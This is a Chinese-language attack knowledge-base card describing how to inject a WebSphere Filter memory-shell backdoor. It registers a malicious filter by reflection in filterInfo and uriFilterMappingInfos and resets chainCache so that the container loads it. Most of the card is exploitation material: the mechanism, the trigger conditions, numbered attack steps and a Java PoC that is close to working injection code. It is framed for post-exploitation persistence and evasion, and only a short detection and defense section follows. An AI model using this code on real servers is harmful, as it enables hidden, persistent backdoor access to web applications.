---
id: web-java-classloader-websphere-filter-memshell-filterinfo-urifiltermappings
title: WebSphere Filter 内存马配置级注册：addFilterInfo + uriFilterMappingInfos 追加入口并重置 chainCache，由容器 _loadFilter 懒实例化恶意 Filter
type: scenario
domain: web
path: web/java/classloader
technique: websphere-filter-memshell-filterinfo-urifiltermapping
tags:
- java
- websphere
- memshell
- filter
- reflection
- webcontainer
- persistence
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1164
  verified_at: '2026-12-13T14:25:00+08:00'
  notes: 已对照原文及全部27张截图核对：过滤链懒加载、filterInfo与uriFilterMappingInfos双注册表、chainCache不可置null且需重置、FilterMapping构造器与getShell执行链均与原文一致；原文未写受影响版本，未设versions；与chaincache-filterwrappers卡为不同注册路线，保留并列
url: /docs/web/java/classloader/web-java-classloader-websphere-filter-memshell-filterinfo-urifiltermappings/
draft: false
kb_aliases:
- WebSphere 配置级 Filter 内存马
- FilterInfo/uriFilterMappingInfos 注入 Filter
- chainCache 重置触发 Filter 链重建
- WebAppConfiguration.addFilterInfo 注册恶意 Filter
- FilterMapping 追加映射内存马
---

## 一句话结论

在 WebSphere Traditional 内拿到任意 Java 代码执行后，反射向 `WebAppConfigurationImpl.filterInfo` 注册一个自定义 `FilterConfig`、向 `uriFilterMappingInfos` 追加对应的 `FilterMapping`，再把 `WebAppFilterManager` 的 `chainCache` 重置为空 map，下一次请求时容器会按自身 `getFilterChainContents → getFilterInstanceWrapper → _loadFilter` 流程把恶意 Filter 实例化并加入过滤链，web.xml 与部署目录均无改动。

## 原理

- **WebSphere 的 Filter 链构建是懒加载的**：请求进入 `WebAppFilterManager.doFilter` 后调用 `getFilterChain(reqURI, ..., DispatcherType.REQUEST)` → `getFilterChainContents(strippedUri, ...)`。后者先查 `chainCache`（key 为 strippedUri 的 `Map<String, FilterChainContents>`）；未命中时取 `this.webAppConfig.getUriFilterMappings()`（即 `WebAppConfigurationImpl.uriFilterMappingInfos`，一个 `ArrayList<FilterMapping>`），遍历每个 `FilterMapping` 用 `uriMatch()` 匹配请求路径，把命中的 filter 名装入 `FilterChainContents._filterNames` 后缓存。
- **filter 名到实例的解析也走两级注册表**：拿到 `FilterChainContents` 后，`getFilterChain()` 对每个名字调 `getFilterInstanceWrapper(name)`；`_filterWrappers`（Hashtable）没有时进入 `loadFilter()` → `_loadFilter()`，后者用 `this.webAppConfig.getFilterInfo(filterName)`（即 `WebAppConfigurationImpl.filterInfo`，`HashMap<name, IFilterConfig>`）取 `FilterConfig`，再按 `getFilterClassName()` 用 WebApp ClassLoader 实例化类，包装成 `FilterInstanceWrapper` 执行 `doFilter`。
- **三个可被反射改写的运行时注册表**：`filterInfo` 决定「名字解析成哪个类」；`uriFilterMappingInfos` 决定「哪个 URL 命中该 filter」；`chainCache` 是前两者的按 URL 缓存结果。只改前两者而不清 `chainCache`，已缓存的 URL 不会重建链；清空缓存后容器会自动用新注册表重建。
- **chainCache 不能置 null**：`WebAppFilterManager` 的声明为 `private Map chainCache = Collections.synchronizedMap(new LinkedHashMap(20, 0.75F, true))`，后续每次请求都会 `chainCache.get(strippedUri)`，直接置 null 会在下一个请求 NPE。原文用同类型的新空 map 覆盖（synchronizedMap + accessOrder=true 的 LinkedHashMap，与容器实现一致，含 `removeEldestEntry size() > 200` 的 LRU 语义）。
- **为什么隐蔽且可持续**：`filterInfo` 与 `uriFilterMappingInfos` 是运行时对象，与磁盘上的 web.xml/部署描述符无关联；容器不在注册时校验来源，只要字段结构正确，容器就会像对待正常配置的 Filter 一样完成实例化（正确设置 ServletContext、包装状态），攻击者无需手工构造 `FilterInstanceWrapper` 或维护 `_filterState`。恶意 Filter 每次命中映射 URL 都会执行，重启应用后消失。
- **函数入口的取法**：`FilterConfig` 在容器内由 `WebAppConfigurationHelper.constructFilterInfos()` 用 `new FilterConfig(displayName, webConfig)` + `setFilterClassName()` + `setName()` 构造，因此可完全复刻；`FilterMapping` 由 `FilterConfig#addMappingForUrlPatterns()` 内 `new FilterMapping(urlPattern, this, null)` 构造，构造器签名 `(String, IFilterConfig, IServletConfig)` 可直接调用。

## 触发条件

- 目标为 WebSphere Traditional（`com.ibm.ws.webcontainer.*` SRT 容器；字段名与内部类布局随版本可能变化，需按目标版本核对）。
- 攻击者已能在目标 Web 应用内执行任意 Java 代码（上传 Servlet/JSP、反序列化、表达式注入等均可作为注入入口）。
- 恶意 Filter 类必须能被该应用的 WebApp ClassLoader 加载：随注入代码一起部署在应用 classpath 中（如以内部类形式），或先 `defineClass` 进 WebApp ClassLoader。
- 注入发生在请求线程内最方便（可从线程变量取上下文）；也可通过其他方式持有 `ServletContext`。
- 目标 filter 名未被占用；注入 URL 模式与业务路径不冲突（用 `/*` 则全站生效）。

## 利用步骤

1. 从当前线程取上下文：遍历 `Thread.currentThread()` 的 `wsThreadLocals` 数组，找到类名含 `WebContainerRequestState` 的元素，依次取 `currentThreadsIExtendedRequest` → `_requestContext` → `request`，得到 `SRTServletRequest`；调用其 `getServletContext()`。
2. 反射 `servletContext.context` 得 `WebAppImpl`，取其 `config`（`WebAppConfigurationImpl`）与 `filterManager`（`WebAppFilterManagerImpl`）。
3. 复刻容器构造：`new com.ibm.ws.webcontainer.filter.FilterConfig(null, webConfig)`，`setFilterClassName(恶意类名)`、`setName(filterName)`，并按需反射写入 `urlPatternMappings`；调用 `webconfig.addFilterInfo(filterConfig)` 把配置放入 `filterInfo`。
4. 重置链缓存：反射取 `filterManager` 超类（`WebAppFilterManager`）的 `chainCache` 字段，写入 `Collections.synchronizedMap(new LinkedHashMap(20, 0.75F, true))`；不能写 null。
5. 追加映射：`new FilterMapping(pattern, filterConfig, null)`，反射取 `webConfig.uriFilterMappingInfos`（ArrayList）并 `add(filterMapping)`。
6. 请求命中 pattern：`chainCache` 未命中 → 遍历新映射匹配 → `FilterChainContents` 记下恶意 filter 名 → `_loadFilter` 用 `filterInfo` 里的类名经 WebApp ClassLoader 实例化 → 恶意 `doFilter` 执行。

## PoC

```java
// 注入体（原文在 Servlet 中 new InjectFilter() 触发 static 块；此处为最小关键步骤）
Object wsThreadLocals = getField(Thread.currentThread(), "wsThreadLocals");
SRTServletRequest req = null;
for (int i = 0; i < Array.getLength(wsThreadLocals); i++) {
    Object o = Array.get(wsThreadLocals, i);
    if (o != null && o.getClass().getName().contains("WebContainerRequestState")) {
        o = getField(o, "currentThreadsIExtendedRequest");
        o = getField(o, "_requestContext");
        req = (SRTServletRequest) getField(o, "request");
        break;
    }
}
Object webApp = getField(req.getServletContext(), "context");            // WebAppImpl
WebAppConfigurationImpl webcfg = (WebAppConfigurationImpl) getField(webApp, "config");

FilterConfig fcfg = new com.ibm.ws.webcontainer.filter.FilterConfig(null, webcfg);
fcfg.setFilterClassName("org.example.InjectFilter$FilterShell");
fcfg.setName("FilterShell");
List<String> patterns = new ArrayList<>();
patterns.add("/*");
Field pf = fcfg.getClass().getDeclaredField("urlPatternMappings");
pf.setAccessible(true);
pf.set(fcfg, patterns);
webcfg.addFilterInfo(fcfg);                                             // filterInfo.put(name, cfg)

WebAppFilterManagerImpl fm = (WebAppFilterManagerImpl) getField(webApp, "filterManager");
Field cf = fm.getClass().getSuperclass().getDeclaredField("chainCache"); // 字段在父类
cf.setAccessible(true);
cf.set(fm, Collections.synchronizedMap(new LinkedHashMap(20, 0.75F, true))); // 不能置 null

FilterMapping mapping = new FilterMapping("/*", fcfg, null);
ArrayList mappings = (ArrayList) getField(getField(fm, "webAppConfig"), "uriFilterMappingInfos");
mappings.add(mapping);
```

恶意 `FilterShell.doFilter` 中即可执行任意操作（原文以打印验证，命中后控制台输出 `getShell!!`）。`getField` 为沿类继承层级 `getDeclaredField + setAccessible` 的反射工具方法。

## 变体与关联

- 与同容器另一条注入路线对比：`[[web-java-classloader-websphere-filter-memshell-chaincache-filterwrappers]]` 直接向 `chainCache` 塞入构造好的 `FilterChainContents`、手工构造 `FilterInstanceWrapper` 放入 `_filterWrappers` 并置 `_filtersDefined=true`；本卡路线改写配置级注册表（`filterInfo` + `uriFilterMappingInfos`）并让容器自身完成实例化，无需维护 wrapper 状态，但必须清空链缓存且恶意类需可被 WebApp ClassLoader 加载。
- 各容器"注册表式" Filter 内存马思路相通：WebLogic 的 `registerFilter`（`[[web-java-component-weblogic-filter-memshell-universal-cachedclasses-registerfilter]]`）、WildFly Undertow 的 managed filters（`[[web-java-component-wildfly-undertow-filter-memshell-deploymentinfo-managedfilters]]`）、GlassFish 的 WebModule filter 列表（`[[web-java-component-glassfish-filter-memshell-webmodule]]`）；注意不同容器的注册表结构与缓存失效方式不同（如 WebLogic 需一并考虑 `HashMap` 缓存）。
- URL 模式设为 `/*` 可全站触发；设为特定业务路径则更隐蔽。
- 注入入口通常接在文件上传、反序列化、表达式注入之后，作为持久化/免杀后门；应用重启后需重新注入。

## 检测与防御

- 检测：内存马排查工具或自定义 Agent 遍历 `WebAppFilterManagerImpl.chainCache`、`WebAppConfigurationImpl.filterInfo`、`uriFilterMappingInfos`，与 web.xml 部署描述符比对，出现配置中不存在的 filter 名/类/映射即告警；JVM 已加载类中出现无对应 class 文件的 Filter 实现；`doFilter` 中的异常输出/外连行为与访问日志不符。
- 防御：及时修补可导致任意代码执行的入口（上传/反序列化/表达式注入），应用侧最小权限；启用 WebSphere 管理安全与审计；对反射访问 `com.ibm.ws.webcontainer.*`、`WebAppConfigurationImpl.addFilterInfo`、替换 `chainCache` 等行为做 RASP 监控；定期重启应用使纯内存注入失效。
